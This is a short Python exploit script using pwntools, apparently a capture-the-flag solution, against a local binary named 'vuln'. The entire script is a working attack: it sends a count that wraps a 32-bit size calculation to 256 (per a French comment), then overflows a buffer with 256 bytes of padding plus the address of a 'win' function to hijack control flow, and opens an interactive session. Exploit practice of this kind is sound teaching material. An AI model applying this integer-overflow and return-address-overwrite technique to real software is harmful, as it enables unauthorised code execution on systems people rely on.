from pwn import *
exe = ELF("./vuln", checksec=False)
p = process([exe.path])
p.recvuntil(b"Donne un count : ")
win = exe.symbols['win']
print(win)
p.sendline(str(0x10000004).encode())   # count provoquant wrap -> total32 = 256
p.recvuntil(b"...")
payload = b"A"*256 + p64(win)
p.send(payload)
p.interactive()
